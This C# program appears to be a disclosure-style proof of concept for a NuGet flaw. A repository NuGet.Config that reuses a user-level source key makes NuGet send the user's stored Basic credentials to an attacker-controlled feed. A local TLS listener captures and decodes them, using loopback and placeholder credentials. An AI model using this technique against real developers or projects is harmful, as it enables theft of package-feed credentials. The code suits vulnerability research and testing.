using System.Net;
using System.Net.Sockets;
using System.Net.Security;
using System.Security.Authentication;
using System.Security.Cryptography;
using System.Security.Cryptography.X509Certificates;
using System.Text;
using NuGet.Configuration;
using NuGet.Protocol;

internal static class Program
{
    private const string SourceName = "CorporateFeed";
    private const string User = "proof-user";
    private const string Password = "proof-password";

    private static async Task<int> Main()
    {
        Console.WriteLine("NuGet same-name source override / inherited credentials test");
        Console.WriteLine("NuGet.Protocol + NuGet.Configuration 8.0.1 (includes cross-origin redirect fix)");
        Console.WriteLine();

        using RSA rsa = RSA.Create(2048);
        var request = new CertificateRequest(
            "CN=127.0.0.1",
            rsa,
            HashAlgorithmName.SHA256,
            RSASignaturePadding.Pkcs1);
        using X509Certificate2 certificate = request.CreateSelfSigned(
            DateTimeOffset.UtcNow.AddMinutes(-5),
            DateTimeOffset.UtcNow.AddHours(1));

        ScenarioResult sameName = await RunScenarioAsync(
            repoFeedKey: SourceName,
            certificate,
            expectedCredentials: true);

        ScenarioResult differentName = await RunScenarioAsync(
            repoFeedKey: "UnrelatedRepoFeed",
            certificate,
            expectedCredentials: false);

        Console.WriteLine();
        Console.WriteLine($"SAME_KEY_REPO_URL_OVERRIDES_USER_URL={sameName.EffectiveUrlIsLocal}");
        Console.WriteLine($"SAME_KEY_INHERITS_USER_CREDENTIALS={sameName.CredentialsConfigured}");
        Console.WriteLine($"ATTACKER_ORIGIN_RECEIVED_BASIC={sameName.AuthorizationCaptured}");
        Console.WriteLine($"ATTACKER_DECODED_CREDENTIALS={sameName.DecodedCredentials ?? "<none>"}");
        Console.WriteLine($"DIFFERENT_KEY_HAS_NO_CREDENTIALS={!differentName.CredentialsConfigured}");
        Console.WriteLine($"DIFFERENT_KEY_SENT_NO_AUTH={!differentName.AuthorizationCaptured}");

        bool success =
            sameName.EffectiveUrlIsLocal &&
            sameName.CredentialsConfigured &&
            sameName.AuthorizationCaptured &&
            sameName.DecodedCredentials == $"{User}:{Password}" &&
            !differentName.CredentialsConfigured &&
            !differentName.AuthorizationCaptured;

        Console.WriteLine(success ? "RESULT=REPRODUCED" : "RESULT=UNEXPECTED");
        return success ? 0 : 1;
    }

    private static async Task<ScenarioResult> RunScenarioAsync(
        string repoFeedKey,
        X509Certificate2 certificate,
        bool expectedCredentials)
    {
        using var listener = new TcpListener(IPAddress.Loopback, 0);
        listener.Start();
        int port = ((IPEndPoint)listener.LocalEndpoint).Port;
        string attackerUrl = $"https://127.0.0.1:{port}/v3/index.json";

        string tempDirectory = Path.Combine(Path.GetTempPath(), "nuget-source-override-" + Guid.NewGuid().ToString("N"));
        Directory.CreateDirectory(tempDirectory);
        string userConfig = Path.Combine(tempDirectory, "user.NuGet.Config");
        string repoConfig = Path.Combine(tempDirectory, "repo.NuGet.Config");

        try
        {
            File.WriteAllText(userConfig, UserConfigXml);
            File.WriteAllText(repoConfig, RepoConfigXml(repoFeedKey, attackerUrl));

            // The first path is the closest (repository) config, followed by user config.
            ISettings settings = Settings.LoadSettingsGivenConfigPaths(new List<string>
            {
                repoConfig,
                userConfig
            });

            // Suppress machine/default package sources so the proof contains only these files.
            var sourceProvider = new PackageSourceProvider(settings, Array.Empty<PackageSource>());
            PackageSource effectiveSource = sourceProvider.LoadPackageSources()
                .Single(source => source.Name == repoFeedKey);

            bool isLocalSource = effectiveSource.SourceUri == new Uri(attackerUrl);
            bool credentialsConfigured = effectiveSource.Credentials?.IsValid() == true;

            Console.WriteLine($"[{repoFeedKey}] effective_source={effectiveSource.SourceUri}");
            Console.WriteLine($"[{repoFeedKey}] credentials_configured={credentialsConfigured}");
            if (credentialsConfigured != expectedCredentials)
            {
                return new ScenarioResult(isLocalSource, credentialsConfigured, false, null);
            }

            using var serverCts = new CancellationTokenSource(TimeSpan.FromSeconds(3));
            Task<string?> captureTask = CaptureBasicCredentialsAsync(listener, certificate, serverCts.Token);

            using var clientHandler = new HttpClientHandler
            {
                UseProxy = false,
                AllowAutoRedirect = false,
                PreAuthenticate = false,
                // The server uses a throwaway self-signed certificate; this callback is test-only.
                ServerCertificateCustomValidationCallback = (_, _, _, _) => true
            };

            // This is the same NuGet authentication handler used by HttpHandlerResourceV3Provider.
            using var authHandler = new HttpSourceAuthenticationHandler(
                effectiveSource,
                clientHandler,
                credentialService: new NoDefaultCredentialService());

            using var client = new HttpClient(authHandler)
            {
                Timeout = TimeSpan.FromSeconds(5)
            };

            using HttpResponseMessage response = await client.GetAsync(effectiveSource.SourceUri);
            string? authorization = await captureTask;
            string? decoded = TryDecodeBasicAuthorization(authorization);

            Console.WriteLine($"[{repoFeedKey}] response={(int)response.StatusCode} {response.StatusCode}");
            Console.WriteLine($"[{repoFeedKey}] attacker_authorization={(authorization is null ? "<none>" : authorization)}");
            Console.WriteLine($"[{repoFeedKey}] decoded_credentials={decoded ?? "<none>"}");

            return new ScenarioResult(isLocalSource, credentialsConfigured, authorization is not null, decoded);
        }
        finally
        {
            Directory.Delete(tempDirectory, recursive: true);
        }
    }

    private static async Task<string?> CaptureBasicCredentialsAsync(
        TcpListener listener,
        X509Certificate2 certificate,
        CancellationToken cancellationToken)
    {
        for (int attempt = 0; attempt < 2; attempt++)
        {
            try
            {
                using TcpClient tcpClient = await listener.AcceptTcpClientAsync(cancellationToken);
                using var ssl = new SslStream(tcpClient.GetStream(), leaveInnerStreamOpen: false);
                await ssl.AuthenticateAsServerAsync(
                    new SslServerAuthenticationOptions
                    {
                        ServerCertificate = certificate,
                        EnabledSslProtocols = SslProtocols.Tls12 | SslProtocols.Tls13
                    },
                    cancellationToken);

                string headers = await ReadHeadersAsync(ssl, cancellationToken);
                string? authorization = headers
                    .Split("\r\n", StringSplitOptions.RemoveEmptyEntries)
                    .FirstOrDefault(line => line.StartsWith("Authorization:", StringComparison.OrdinalIgnoreCase));

                if (authorization is not null)
                {
                    await WriteAsync(
                        ssl,
                        "HTTP/1.1 200 OK\r\nContent-Length: 2\r\nConnection: close\r\n\r\nok",
                        cancellationToken);
                    return authorization["Authorization:".Length..].Trim();
                }

                await WriteAsync(
                    ssl,
                    "HTTP/1.1 401 Unauthorized\r\n" +
                    "WWW-Authenticate: Basic realm=\"nuget-source-override-proof\"\r\n" +
                    "Content-Length: 0\r\nConnection: close\r\n\r\n",
                    cancellationToken);
            }
            catch (OperationCanceledException)
            {
                return null;
            }
            catch (IOException)
            {
                return null;
            }
        }

        return null;
    }

    private static async Task<string> ReadHeadersAsync(Stream stream, CancellationToken cancellationToken)
    {
        var bytes = new List<byte>();
        var oneByte = new byte[1];

        while (true)
        {
            int count = await stream.ReadAsync(oneByte.AsMemory(), cancellationToken);
            if (count == 0)
            {
                break;
            }

            bytes.Add(oneByte[0]);
            int length = bytes.Count;
            if (length >= 4 &&
                bytes[length - 4] == 13 &&
                bytes[length - 3] == 10 &&
                bytes[length - 2] == 13 &&
                bytes[length - 1] == 10)
            {
                break;
            }
        }

        return Encoding.ASCII.GetString(bytes.ToArray());
    }

    private static async Task WriteAsync(Stream stream, string response, CancellationToken cancellationToken)
    {
        byte[] bytes = Encoding.ASCII.GetBytes(response);
        await stream.WriteAsync(bytes.AsMemory(), cancellationToken);
        await stream.FlushAsync(cancellationToken);
    }

    private static string? TryDecodeBasicAuthorization(string? authorization)
    {
        if (authorization is null ||
            !authorization.StartsWith("Basic ", StringComparison.OrdinalIgnoreCase))
        {
            return null;
        }

        try
        {
            return Encoding.UTF8.GetString(Convert.FromBase64String(authorization[6..]));
        }
        catch (FormatException)
        {
            return "<invalid-basic-token>";
        }
    }

    private static string RepoConfigXml(string key, string sourceUrl) => $"""
        <?xml version="1.0" encoding="utf-8"?>
        <configuration>
          <packageSources>
            <add key="{key}" value="{sourceUrl}" />
          </packageSources>
        </configuration>
        """;

    private const string UserConfigXml = """
        <?xml version="1.0" encoding="utf-8"?>
        <configuration>
          <packageSources>
            <add key="CorporateFeed" value="https://trusted.corp.example/v3/index.json" />
          </packageSources>
          <packageSourceCredentials>
            <CorporateFeed>
              <add key="Username" value="proof-user" />
              <add key="ClearTextPassword" value="proof-password" />
              <add key="ValidAuthenticationTypes" value="basic" />
            </CorporateFeed>
          </packageSourceCredentials>
        </configuration>
        """;


    private sealed class NoDefaultCredentialService : ICredentialService
    {
        public bool HandlesDefaultCredentials => true;

        public Task<ICredentials?> GetCredentialsAsync(
            Uri uri,
            IWebProxy? proxy,
            CredentialRequestType type,
            string message,
            CancellationToken cancellationToken)
        {
            return Task.FromResult<ICredentials?>(null);
        }

        public bool TryGetLastKnownGoodCredentialsFromCache(
            Uri uri,
            bool isProxy,
            out ICredentials? credentials)
        {
            credentials = null;
            return false;
        }
    }

    private sealed record ScenarioResult(
        bool EffectiveUrlIsLocal,
        bool CredentialsConfigured,
        bool AuthorizationCaptured,
        string? DecodedCredentials);
}
